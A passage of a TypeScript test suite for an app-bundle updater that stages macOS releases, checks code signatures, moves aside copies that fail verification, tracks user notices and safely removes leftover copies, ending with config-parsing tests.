    const t = rig(state, { stageOnly: true, listFails: true, kinds: { [S071]: "dir" } });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(res.log.join("\n")).toContain("not made");
    expect(t.downloads).toEqual([]);
    expect(t.notices).toEqual([]);
    expect(wentAway(t.events)).toEqual([]);
    const file = rig(state, { stageOnly: true, listFails: true, kinds: { [S071]: "file" } });
    expect((await file.run()).status).toBe("held");
    const u = rig(state, { stageOnly: true, listFails: true, installed: INST1 });
    await u.run();
    expect(wentAway(u.events)).toEqual([]);
    // A listing over its output bound or past its timeout is not a listing either.
    for (const w of [{ listCut: true }, { timesOut: "listing" }] as World[]) {
      const c = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.0")], ...w });
      const rc = await c.run();
      expect(rc.status).toBe("current");
      expect(wentAway(c.events)).toEqual([]);
    }
  });
  test("an existing staged copy that still passes: same line, no download, no review, no second notice, nothing removed", async () => {
    // Fails on: the staged-copy check before the review (a second run downloaded again or noticed again).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], noticed: "0.7.1\n" });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(res.prompts).toEqual([]);
    expect(t.downloads).toEqual([]);
    expect(hdiutil(t.calls)).toEqual([]);
    expect(t.notices).toEqual([]);
    expect(wentAway(t.events)).toEqual([]);
    expect(res.note).toContain(`ready at ${S071}`);
  });
  test("a notice that failed is sent again the next run and recorded only when it went out", async () => {
    // Fails on: the record write after a send (a failed notice was recorded, or a sent one was not, and the person never heard or heard twice).
    const { state } = project();
    const first = rig(state, { stageOnly: true, notifyFails: true });
    const r1 = await first.run();
    expect(r1.status).toBe("staged");
    expect(first.notices).toHaveLength(1);
    expect(first.store.has(first.noticePath)).toBe(false);
    expect(r1.log.join("\n")).toContain("the next run sends it");
    const second = rig(state, { stageOnly: true, copies: [N("0.7.1")] });
    const r2 = await second.run();
    expect(r2.status).toBe("staged");
    expect(second.notices).toHaveLength(1);
    expect(second.store.get(second.noticePath)).toBe("0.7.1\n");
    expect(second.downloads).toEqual([]);
    const third = rig(state, { stageOnly: true, copies: [N("0.7.1")], noticed: "0.7.1\n" });
    await third.run();
    expect(third.notices).toEqual([]);
  });
  test("a copy that no longer passes loses the ready name at once, the summary and one notice say do not swap it in, and it is deleted when a fresh copy is verified", async () => {
    // Fails on: failCopy (the bad copy kept the ready name that the first notice named), and the removal of failedCopies after the fresh copy.
    const { state } = project();
    const FAILED = `${APP}.failed-oupdate-0.7.1`;
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, noticed: "0.7.1\n" });
    const res = await t.run();
    expect(res.status).toBe("staged");
    const iAside = t.calls.findIndex((c) => c[0] === "/bin/mv" && c[1] === S071 && c[2] === FAILED);
    const iDownload = t.events.length; // events only list mv and remove
    void iDownload;
    const iCheckFresh = t.calls.findLastIndex((c) => c[0] === "/usr/bin/codesign" && c.at(-1) === `${APP}.new-oupdate`);
    const iDelete = t.calls.findIndex((c) => c[0] === "/bin/mv" && c[1] === FAILED && c[2] === GONE);
    const iIn = t.calls.findIndex((c) => c[0] === "/bin/mv" && c[1] === `${APP}.new-oupdate` && c[2] === S071);
    expect(iAside).toBeGreaterThanOrEqual(0);
    expect(iCheckFresh).toBeGreaterThan(iAside);
    expect(iIn).toBeGreaterThan(iCheckFresh);
    expect(iDelete).toBeGreaterThan(iIn);
    // The record was cleared, so the fresh copy is told: first the failed-copy notice, then the ready one.
    expect(t.notices).toHaveLength(2);
    expect(t.notices[0]).toContain("do not swap it in");
    expect(t.notices[1]).toContain("is verified and ready");
    expect(t.store.get(t.noticePath)).toBe("0.7.1\n");
    expect(res.note).not.toContain("failed-oupdate");
  });
  test("a bad copy and a fresh copy that cannot be made: every result says do not swap it in, naming where the copy lies", async () => {
    // Fails on: fin() on held, failed, FLAG, unchecked and dry-run results (the warning was only on the staged row).
    const { state } = project();
    const FAILED = `${APP}.failed-oupdate-0.7.1`;
    const base = { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" } } as World;
    const cases: [string, World, string[], string][] = [
      ["download fails", { downloadFails: true }, [], "failed"],
      ["fresh copy also bad", { staged: { team: "EVIL" } }, [], "held"],
      ["reviewer FLAG", {}, ['FLAG\n1. FLAG: "version = \\"0.7.1\\"" indicator 2'], "held"],
    ];
    for (const [name, w, answers, status] of cases) {
      const t = rig(state, { ...base, ...w });
      const res = await t.run(answers);
      expect([name, res.status]).toEqual([name, status]);
      expect([name, res.note]).toEqual([name, expect.stringContaining(`no longer passes (signer Team ID changed TEAMAAAAA1 → unsigned), it is now at ${FAILED}, do not swap it in`)]);
      expect(t.events).toContain(`mv ${S071} ${FAILED}`);
      expect(wentAway(t.events)).toEqual([]);
    }
    // The next run: the failed copy is in the listing and stays in the summary until it is replaced.
    const next = rig(state, { stageOnly: true, copies: ["Example.app.failed-oupdate-0.7.1"], downloadFails: true });
    const rn = await next.run();
    expect(rn.status).toBe("failed");
    expect(rn.note).toContain(`the copy 0.7.1 failed its check and lies at ${FAILED}, do not swap it in`);
    // A dry run names it in the summary too and moves nothing (fix2-736: the note is on every result, a dry run included).
    const dry = rig(state, { ...base });
    const rd = await dry.run([], true);
    expect(rd.status).toBe("dry-run");
    expect(rd.log.join("\n")).toContain("would move it aside as .failed-oupdate-0.7.1");
    expect(rd.note).toContain("the staged copy 0.7.1 no longer passes (signer Team ID changed TEAMAAAAA1 → unsigned), do not swap it in");
    expect(dry.events).toEqual([]);
    // The failed copy is removed once the installed version is that one or newer.
    const gone = rig(state, { stageOnly: true, installed: INST1, copies: ["Example.app.failed-oupdate-0.7.1"] });
    await gone.run();
    expect(wentAway(gone.events)).toEqual([FAILED]);
  });
  test("a bad copy that cannot be moved aside: no fresh staging over it, the note and the notice say it is still at the ready path", async () => {
    // Fails on: the `!(await failCopy(...))` return (a fresh copy was moved onto a path that is occupied, or the person heard nothing).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, mvFail: 1 });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(res.note).toContain(`it could not be moved aside and is still at ${S071}, do not swap it in`);
    expect(t.notices).toHaveLength(1);
    expect(t.notices[0]).toContain(`still at ${S071}`);
    expect(t.downloads).toEqual([]);
  });
  test("the notice record is cleared before the bad copy is moved aside, and a clearing that fails is said (OUP-742 L2)", async () => {
    // Fails on: the order in failCopy (a run cut off between the rename and the clearing left the record, and the next fresh 0.7.1 was read as "already told" and went untold).
    const { state } = project();
    const FAILED = `${APP}.failed-oupdate-0.7.1`;
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, noticed: "0.7.1\n", downloadFails: true });
    await t.run();
    const iClear = t.events.indexOf(`remove ${t.noticePath}`);
    const iMove = t.events.indexOf(`mv ${S071} ${FAILED}`);
    expect(iMove).toBeGreaterThanOrEqual(0);
    expect(iClear).toBeGreaterThanOrEqual(0);
    expect(iClear).toBeLessThan(iMove);
    // a clearing that throws is one line, not silence
    const s = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, noticed: "0.7.1\n", downloadFails: true, removeThrows: [t.noticePath] });
    const res = await s.run();
    expect(res.log.join("\n")).toContain("the notice record could not be cleared");
  });
  test("a failed-copy notice that could not be sent goes the next run that finds the copy, once (OUP-742 L2)", async () => {
    // Fails on: the ignored result of tell in failCopy and the missing retry in the listing (the copy lay at the failed name and the only notice the person had said "ready").
    const { state } = project();
    const first = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, notifyFails: true, downloadFails: true });
    const r1 = await first.run();
    expect(r1.status).toBe("failed");
    expect(r1.log.join("\n")).toContain("the notice of the failed copy was not sent");
    const toldPath = join(state, "appbundle", "exampleapp", "failed-noticed-0.7.1");
    expect(first.store.has(toldPath)).toBe(false); // not sent, so not recorded
    // the next run finds the copy in the listing and sends what it owes (the run itself ends failed on its own download: that notice is the lane's own, so count only the failed-copy one)
    const second = rig(state, { stageOnly: true, copies: ["Example.app.failed-oupdate-0.7.1"], downloadFails: true });
    await second.run();
    const owed = second.notices.filter((n) => n.includes("staged copy failed"));
    expect(owed).toHaveLength(1);
    expect(owed[0]).toContain("do not swap it in");
    expect(second.store.get(toldPath)).toBe("told\n"); // the run that sends the debt records it
    // told once: the run after stays quiet
    const third = rig(state, { stageOnly: true, copies: ["Example.app.failed-oupdate-0.7.1"], downloadFails: true, failedTold: ["0.7.1"] });
    await third.run();
    expect(third.notices.filter((n) => n.includes("staged copy failed"))).toEqual([]);
  });
  test("the told record of a failed copy goes with the copy when it is removed (OUP-742)", async () => {
    // Fails on: the failed-noticed record never cleared: a later failed copy of that version would sit untold forever because the record still said it was told.
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: ["Example.app.failed-oupdate-0.7.1"], failedTold: ["0.7.1"] });
    const res = await t.run();
    expect(res.status).toBe("staged"); // the failed copy is replaced by the fresh verified one and goes
    expect(t.store.has(join(state, "appbundle", "exampleapp", "failed-noticed-0.7.1"))).toBe(false);
  });
  test("the open record of a bad copy ends with the told record written by the lane (OUP-742)", async () => {
    // Fails on: the lane not handing releaseDeps a markFailed: the sequence moved its bad copy aside and told it, no lane record was written, and the next run's copy listing would send a second "failed its check" notice for a reason that is not what happened.
    const { state } = project();
    const APP = "/Applications/Example.app";
    const t = rig(state, {
      installed: { ver: "1.0.0", id: "app.exampleapp", team: "TEAMAAAAA1" },
      release: { restart: ["/bin/true"], command: ["/bin/true"], timeoutSec: 5 },
      record: { v: 1, entry: "exampleapp", app: APP, from: "1.0.0", to: "1.1.0", backup: `${APP}.bak-oupdate-1.0.0`, staged: `${APP}.staged-oupdate-1.1.0`, failed: `${APP}.failed-oupdate-1.1.0`, step: "back", verdict: "bad", why: "the command exited 1", attempts: 1, afterOwed: false },
      kinds: { [APP]: "dir", [`${APP}.failed-oupdate-1.1.0`]: "dir" },
      rels: [{ tag_name: "v1.0.0", prerelease: false, draft: false, assets: [] }],
    });
    await t.run();
    expect(t.store.get(join(state, "appbundle", "exampleapp", "failed-noticed-1.1.0"))).toBe("told\n");
  });
  test("a hand swap during the check: the copy that is gone is said gone, not 'still at the ready path', and no notice goes (OUP-742 L3)", async () => {
    // Fails on: failCopy's "still at <path>" text (the path was empty: the person had just moved that very copy in under the app's name).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" }, copyGoneDuringCheck: true, downloadFails: true });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(res.log.join("\n")).toContain("is gone (swapped in by hand?)");
    expect(res.log.join("\n")).not.toContain("still at");
    expect(res.note).not.toContain("do not swap it in");
    expect(t.notices).toEqual([]);
  });
  test("a temp copy of an earlier version that could not be cleared is never copied over (OUP-742 L6)", async () => {
    // Fails on: the unchecked rm before ditto (the new bundle was merged into the old leftover and every later run blamed the release for a leftover on disk).
    const { state } = project();
    const NEW = `${APP}.new-oupdate`;
    const t = rig(state, { stageOnly: true, kinds: { [NEW]: "dir" }, removeThrows: [NEW] });
    const res = await t.run();
    expect(res.status).toBe("failed");
    expect(res.note).toContain(`${NEW} could not be cleared`);
    expect(t.calls.some((c) => c[0] === "/usr/bin/ditto")).toBe(false);
  });
  test.each([
    ["a check that ended 143 (killed)", { copy: { codesign: 143 } }],
    ["a check that could not be spawned (127)", { copy: { codesign: 127 } }],
    ["a check over its output bound (125)", { copy: { codesign: 125 } }],
    ["oupdate stopping while every read passes", { stopping: true }],
  ] as [string, World][])("%s: the copy stays, one line, no staged row, no download, no notice", async (_n, w) => {
    // Fails on: the three-way answer of check() (a check that was not made was read as "says no" and the good copy was removed).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], noticed: "0.7.1\n", ...w });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(res.note).toBe("");
    expect(res.log.join("\n")).toContain("was not checked");
    expect(wentAway(t.events)).toEqual([]);
    expect(t.removed.filter((p) => p.includes("staged-oupdate"))).toEqual([]);
    expect(t.downloads).toEqual([]);
    expect(t.notices).toEqual([]);
  });
  test("through the stop state itself: the exec that was not started (143, 'oupdate is stopping') leaves the copy", async () => {
    // Fails on: the STOPPING_NOT_STARTED / rc test in check() (killLive sets the flag, the real exec answers 143 without running, the copy was removed).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], viaStopState: true });
    await killLive(0, { waitMs: 0 });
    try {
      const res = await t.run();
      expect(res.status).toBe("unchecked");
      expect(wentAway(t.events)).toEqual([]);
    } finally {
      resetStopping();
    }
  });
  test("a fresh copy whose check was not made is neither staged nor held", async () => {
    // Fails on: the `unchecked && b.stageOnly` branch after the copy out of the image (a killed check held the release and flagged the run).
    const { state } = project();
    const t = rig(state, { stageOnly: true, staged: { codesign: 143 } });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(t.events.some((e) => e.includes("staged-oupdate"))).toBe(false);
    expect(t.notices).toEqual([]);
  });
  test("a newer release: the notice goes out, then the older copy goes, and only after the new one is in place", async () => {
    // Fails on: the order in the staging branch (the only valid copy was gone, or the notice not out, while the new one was staged).
    const { state } = project();
    const t = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1")] });
    const res = await t.run();
    expect(res.status).toBe("staged");
    const move = moved(t.events, `${APP}.new-oupdate`, S("0.7.2"));
    const notice = t.events.indexOf("notice");
    const drop = moved(t.events, S071, GONE);
    expect(move).toBeGreaterThanOrEqual(0);
    expect(notice).toBeGreaterThan(move);
    expect(drop).toBeGreaterThan(notice);
    // The new copy failing to move keeps the older one.
    const t2 = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1")], mvFail: 1 });
    expect((await t2.run()).status).toBe("failed");
    expect(wentAway(t2.events)).toEqual([]);
  });
  test("a removal that throws is a log line: the staged row and the notice stay, the run is not a failure", async () => {
    // Fails on: the catch in removeCopy and around dropOlder (a throw from the removal made the entry FAILED and hid the staged row).
    const { state } = project();
    const t = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1")], removeThrows: [GONE] });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(res.note).toContain("staged: 0.7.2 is ready");
    expect(t.notices).toHaveLength(1);
    // The rename worked, so the copy counts as removed; the delete that threw is one line that says where the rest lies.
    expect(res.log.join("\n")).toContain(`moved ${S071} aside (older than the staged 0.7.2) but could not delete it (EPERM); the rest lies at ${GONE}`);
    // A working directory that cannot be cleaned (a volume that did not detach) is a line too, and the staged row stays.
    const rdir = join(state, "appbundle", "exampleapp", "v0.7.1");
    const c = rig(state, { stageOnly: true, removeThrows: [rdir] });
    const rc = await c.run();
    expect(rc.status).toBe("staged");
    expect(rc.log.join("\n")).toContain("cleanup of the working files failed (EPERM)");
    // Without stageOnly the same throw is the base's: it ends the entry.
    await expect(rig(state, { removeThrows: [rdir] }).run()).rejects.toThrow("EPERM");
  });
  test("after the hand swap the leftover copies at or below the installed version go, a newer one stays and is called out as no longer the newest release", async () => {
    // Fails on: the version test on the listed copies, and the staleNotes line (a swapped-in release left its copy for ever; a withdrawn release stayed ready to swap without a word).
    const { state } = project();
    const t = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.1"), N("0.7.0"), N("0.7.2")], noticed: "0.7.1\n" });
    const res = await t.run();
    expect(res.status).toBe("current");
    expect(wentAway(t.events).sort()).toEqual([S("0.7.0"), S071]);
    expect(t.removed).toContain(t.noticePath);
    expect(touched(t.calls)).toBe(false);
    expect(res.note).toBe("exampleapp staged: 0.7.2 is no longer the newest stable release (0.7.1), do not swap it in");
    expect(res.log.join("\n")).toContain("do not swap it in");
    expect(wentAway(t.events)).not.toContain(S("0.7.2"));
  });
  test("only a real directory of the exact name is removed: a link, a line break, a trailing space, another app and other lane names stay", async () => {
    // Fails on: the name regex, the folder check, the lstat before a removal and the missing trim in stagedCopies / removeCopy.
    const { state } = project();
    const foreign = [N("0.7.0\n"), `${N("0.7.0")} `, N("0.7.0.bak"), N("latest"), N("0.7"), "Other.app.staged-oupdate-0.7.0", "xExample.app.staged-oupdate-0.7.0", "Example.app.new-oupdate", "Example.app.bak-oupdate-0.7.0"];
    const t = rig(state, { stageOnly: true, installed: INST1, copies: [...foreign, N("0.7.0")] });
    await t.run();
    expect(wentAway(t.events)).toEqual([S("0.7.0")]);
    const find = t.calls.find((c) => c[0] === "/usr/bin/find" && c.includes("-type"))!;
    expect(find.slice(1, 6)).toEqual(["/Applications/", "-maxdepth", "1", "-type", "d"]);
    expect(find.at(-1)).toBe("-print0");
    // A link at the exact name (the listing never shows one, a changed folder might) is not removed.
    const l = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.0")], kinds: { [S("0.7.0")]: "link" } });
    const rl = await l.run();
    expect(wentAway(l.events)).toEqual([]);
    expect(rl.log.join("\n")).toContain("not a real directory");
  });
  test("the folder the live app resolves into is never removed, whether the app is a link to it or lies inside it", async () => {
    // Fails on: the realpath check in removeCopy (a swap done with ln -s lost the live app).
    const { state } = project();
    for (const live of [S071, `${S071}/Contents`, "/Real/Example.app.staged-oupdate-0.7.1"]) {
      const t = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.1")], real: { [APP]: live, [S071]: live.startsWith("/Real") ? live : S071 } });
      const res = await t.run();
      expect(wentAway(t.events)).toEqual([]);
      expect(res.log.join("\n")).toContain("resolves into it");
    }
  });
  test("a dry run says it would stage and changes nothing: a fresh stage, a bad copy, a good copy beside an older one, a leftover", async () => {
    // Fails on: the dry-run guards of the stage branch, removeCopy callers and noticeOnce (a dry run moved, removed, wrote or told).
    const { state } = project();
    const fresh = rig(state, { stageOnly: true });
    const r1 = await fresh.run([], true);
    expect(r1.status).toBe("dry-run");
    expect(r1.log.join("\n")).toContain(`dry-run: would stage ${ASSET} as ${S071}`);
    expect(fresh.events).toEqual([]);
    expect(fresh.downloads).toEqual([]);
    const bad = rig(state, { stageOnly: true, copies: [N("0.7.1")], copy: { team: "EVIL" } });
    const r2 = await bad.run([], true);
    expect(r2.status).toBe("dry-run");
    expect(r2.log.join("\n")).toContain("would move it aside as .failed-oupdate-0.7.1");
    expect(bad.events).toEqual([]);
    const good = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.2"), N("0.7.1")] });
    const r3 = await good.run([], true);
    expect(r3.status).toBe("staged");
    expect(r3.log.join("\n")).toContain(`dry-run: would remove ${S071} (older than the staged 0.7.2)`);
    expect(good.events).toEqual([]);
    expect(good.notices).toEqual([]);
    expect(good.store.size).toBe(0);
    const done = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.1")] });
    await done.run([], true);
    expect(done.events).toEqual([]);
  });
  describe("on real folders (find, mv, links and files in a temp folder)", () => {
    const mk = () => {
      const root = mkdtempSync(join(tmpdir(), "oupdate-stage-"));
      dirs.push(root);
      const dir = join(root, "Apps");
      mkdirSync(dir);
      mkdirSync(join(dir, "Example.app"));
      const dirOf = (n: string) => mkdirSync(join(dir, n));
      dirOf(N("0.7.0"));
      writeFileSync(join(dir, N("0.7.0"), "inside"), "x");
      mkdirSync(join(root, "elsewhere"));
      symlinkSync(join(root, "elsewhere"), join(dir, N("0.6.9")));
      writeFileSync(join(dir, N("0.6.8")), "a file");
      dirOf(`${N("0.6.7")}\n`);
      dirOf(`${N("0.6.6")} `);
      dirOf("Other.app.staged-oupdate-0.6.5");
      dirOf("Example.app.bak-oupdate-0.6.4");
      return { root, dir };
    };
    const names = (d: string) => readdirSync(d).sort();
    const KEPT = [N("0.6.9"), N("0.6.8"), `${N("0.6.7")}\n`, `${N("0.6.6")} `, "Other.app.staged-oupdate-0.6.5", "Example.app.bak-oupdate-0.6.4", "Example.app"].sort();
    test("the real find lists only real directories of the exact name; the leftover goes, everything else stays", async () => {
      // Fails on: -type d, -print0 and the name check in stagedCopies, and the lstat in removeCopy, against the real tools.
      const { state } = project();
      const { dir } = mk();
      const t = rig(state, { stageOnly: true, installed: INST1, appDir: dir, realFs: true });
      const res = await t.run();
      expect(res.status).toBe("current");
      expect(names(dir)).toEqual(KEPT);
      expect(t.events.filter((e) => e.startsWith("mv "))).toEqual([`mv ${join(dir, N("0.7.0"))} ${join(dir, "Example.app.removing-oupdate")}`]);
      expect(existsSync(join(dir, "Example.app.removing-oupdate"))).toBe(false);
    });
    test("the app's parent folder being a link changes nothing", async () => {
      // Fails on: the trailing "/" of the find operand (a link parent listed nothing, and the staged path was then taken for foreign).
      const { state } = project();
      const { root, dir } = mk();
      const viaLink = join(root, "Link");
      symlinkSync(dir, viaLink);
      const t = rig(state, { stageOnly: true, installed: INST1, appDir: viaLink, realFs: true });
      await t.run();
      expect(names(dir)).toEqual(KEPT);
    });
    test("a link or a file at the staged path is a hold on the real folder", async () => {
      // Fails on: the lstat check after the listing, against a real link and a real file.
      const { state } = project();
      const { dir } = mk();
      symlinkSync(join(dir, "Example.app"), join(dir, S("0.7.1").split("/").at(-1)!));
      const t = rig(state, { stageOnly: true, appDir: dir, realFs: true });
      const res = await t.run();
      expect(res.status).toBe("held");
      expect(t.downloads).toEqual([]);
    });
    test("a real file at the staged path is a hold too, and is left as it was", async () => {
      // Fails on: the lstat check after the listing, against a real file.
      const { state } = project();
      const { dir } = mk();
      writeFileSync(join(dir, S("0.7.1").split("/").at(-1)!), "mine");
      const t = rig(state, { stageOnly: true, appDir: dir, realFs: true });
      const res = await t.run();
      expect(res.status).toBe("held");
      expect(t.downloads).toEqual([]);
      expect(readFileSync(join(dir, S("0.7.1").split("/").at(-1)!), "utf8")).toBe("mine");
    });
  });
  test("a check that times out is not made: the copy stays, no FAILED, no staged row", async () => {
    // Fails on: the `r.timedOut` test and the soft flag in check() (a timeout threw PhaseTimeout and the entry was FAILED with its log lost).
    const { state } = project();
    const t = rig(state, { stageOnly: true, copies: [N("0.7.1")], timesOut: "check", noticed: "0.7.1\n" });
    const res = await t.run();
    expect(res.status).toBe("unchecked");
    expect(res.log.join("\n")).toContain("codesign timed out");
    expect(wentAway(t.events)).toEqual([]);
    expect(t.calls.filter((c) => c[0] === "/usr/bin/find" || c[0] === "/usr/bin/codesign").length).toBeGreaterThan(0);
  });
  test("without stageOnly a stop changes nothing against the base: the checks are read as they always were", async () => {
    // Fails on: `detect` in check() (a default entry turned a stop into a hold).
    const { state } = project();
    const t = rig(state, { stopping: true });
    expect((await t.run()).status).toBe("upgraded");
    const k = rig(state, { staged: { codesign: 143 } });
    const rk = await k.run();
    expect(rk.status).toBe("held");
    expect(rk.note).toContain("codesign --verify --deep --strict fails on the new bundle");
  });
  test("a move aside that fails keeps the copy and says so", async () => {
    // Fails on: the rc check of the move to the removal temp name in removeCopy (a copy was reported removed that was not).
    const { state } = project();
    const t = rig(state, { stageOnly: true, installed: INST1, copies: [N("0.7.0")], mvFail: 1 });
    const res = await t.run();
    expect(res.log.join("\n")).toContain(`kept ${S("0.7.0")}: moving it aside ended 1`);
    expect(res.log.join("\n")).not.toContain("removed");
  });
  test("a live app that cannot be resolved right now (mid hand swap) keeps every copy", async () => {
    // Fails on: the `!live` guard in touchable (a copy was removed while the person had moved the app aside).
    const { state } = project();
    const t = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1")], unresolvable: true });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(wentAway(t.events)).toEqual([]);
    expect(res.log.join("\n")).toContain("cannot be resolved right now");
  });
  test("the older copy is kept when the notice of the newer one was not sent, and goes the next run once it was", async () => {
    // Fails on: `told` in afterReady (an older copy that the person was told about went without a word about the new one).
    const { state } = project();
    const t = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1")], notifyFails: true });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(wentAway(t.events)).toEqual([]);
    expect(res.log.join("\n")).toContain("the notice of 0.7.2 was not sent");
    // and it really goes the next run, once the notice went out (the "goes the next run" half of the name)
    const again = rig(state, { stageOnly: true, ...R2, copies: [N("0.7.1"), N("0.7.2")] });
    const r2 = await again.run();
    expect(r2.status).toBe("staged");
    expect(again.notices).toHaveLength(1);
    expect(again.store.get(again.noticePath)).toBe("0.7.2\n");
    expect(wentAway(again.events)).toEqual([S("0.7.1")]);
  });
  test("every result carries the withdrawn-release note, a held one included; a dry run too", async () => {
    // Fails on: fin() in held (the warning about a staged copy newer than the newest release was only in the log).
    const { state } = project();
    const w = { stageOnly: true, installed: { ver: "0.7.0", id: "app.exampleapp", team: "TEAMAAAAA1" }, copies: [N("0.7.2")] } as World;
    const held = await rig(state, w).run(['FLAG\n1. FLAG: "version = \\"0.7.1\\"" indicator 2']);
    expect(held.status).toBe("held");
    expect(held.note).toContain("staged: 0.7.2 is no longer the newest stable release (0.7.1), do not swap it in");
    expect((await rig(state, w).run([], true)).note).toContain("do not swap it in");
  });
  test("the notice record is spent once its version is the installed one: a version staged again after a rollback is told again", async () => {
    // Fails on: the record check against oldVer at the start of the stageOnly block (the record stayed after a swap by mv, and a later staging of the same version was silent).
    const { state } = project();
    const t = rig(state, { stageOnly: true, installed: INST1, noticed: "0.7.1\n" });
    await t.run();
    expect(t.removed).toContain(t.noticePath);
    const keep = rig(state, { stageOnly: true, noticed: "0.7.1\n" });
    await keep.run();
    expect(keep.removed).not.toContain(keep.noticePath);
  });
  test("an app configured with a doubled slash finds its own copy: the paths are built from the folder and the file name", async () => {
    // Fails on: pathOf (stagePath was plain concatenation, never equal to the listed path, so a good copy was a hold on every run).
    const { state } = project();
    const t = rig(state, { stageOnly: true, appDir: "/Applications/", copies: [N("0.7.1")], noticed: "0.7.1\n" });
    const res = await t.run();
    expect(res.status).toBe("staged");
    expect(t.downloads).toEqual([]);
  });
});

describe("config", () => {
  const base = { apply: { stateDir: "/s" } };
  test("stageOnly: parsed, off by default, a non-boolean is an error, and with restart it is refused", () => {
    // Fails on: the stageOnly parse and the restart check in appBundle (config.ts).
    const one = (extra: Record<string, unknown>) => parseApplyConfig(JSON.stringify({ apply: { ...base.apply, appBundles: [{ name: "o", app: "/A/o.app", repo: REPO, asset: "x", ...extra }] } }), "h").appBundles[0]!;
    expect(one({}).stageOnly).toBeUndefined();
    expect(one({ stageOnly: false }).stageOnly).toBeUndefined();
    expect(one({ stageOnly: true }).stageOnly).toBe(true);
    expect(() => one({ stageOnly: "yes" })).toThrow("stageOnly must be true or false");
    expect(() => one({ stageOnly: true, restart: ["/bin/bash", "/w.sh"] })).toThrow("stageOnly and restart cannot be set together");
    expect(one({ stageOnly: false, restart: ["/bin/bash", "/w.sh"] }).restart).toEqual(["/bin/bash", "/w.sh"]);
  });
  test("two entries with one name or one app path are refused when one has a release block, and load as before when none has", () => {
    const rel = { restart: ["/b/restart"], command: ["/b/command"] };
    const entry = (name: string, app: string, release = false) => ({ name, app, repo: REPO, asset: "x", ...(release ? { stageOnly: true, release: rel } : {}) });
    const parse = (...e: unknown[]) => parseApplyConfig(JSON.stringify({ apply: { ...base.apply, appBundles: e } }), "h");
    expect(() => parse(entry("a", "/A/a.app", true), entry("a", "/A/b.app"))).toThrow("the name a is used by another entry");
    expect(() => parse(entry("a", "/A/a.app"), entry("b", "/A/a.app", true))).toThrow("the app /A/a.app is used by another entry");
    expect(parse(entry("a", "/A/a.app"), entry("a", "/A/b.app")).appBundles).toHaveLength(2);
    expect(parse(entry("a", "/A/a.app"), entry("b", "/A/b.app")).appBundles).toHaveLength(2);
  });
  test("appBundles parses and defaults to none", () => {
    expect(parseApplyConfig(JSON.stringify(base), "h").appBundles).toEqual([]);
    const c = parseApplyConfig(JSON.stringify({ apply: { ...base.apply, appBundles: [{ name: "exampleapp", app: "/Applications/Example.app", repo: REPO, asset: "x", restart: ["/bin/bash", "/w.sh"] }] } }), "h");
    expect(c.appBundles[0]!.repo).toBe(REPO);
  });
  test.each([
    [{ name: "o", app: "rel/Example.app", repo: REPO, asset: "x" }, "absolute"],
    [{ name: "o", app: "/A/Example", repo: REPO, asset: "x" }, ".app"],
    [{ name: "o", app: "/A/o.app", repo: "nope", asset: "x" }, "owner/name"],
    [{ name: "o", app: "/A/o.app", repo: REPO, asset: "(" }, "regular expression"],
    [{ name: "o", app: "/A/o.app", repo: REPO, asset: "x", extra: 1 }, "unknown key"],
    [{ name: "o", app: "/A/o.app", repo: REPO, asset: "x", restart: ["relative"] }, "absolute"],
  ])("rejects %j", (b, msg) => {
    expect(() => parseApplyConfig(JSON.stringify({ apply: { ...base.apply, appBundles: [b] } }), "h")).toThrow(msg);
  });
});
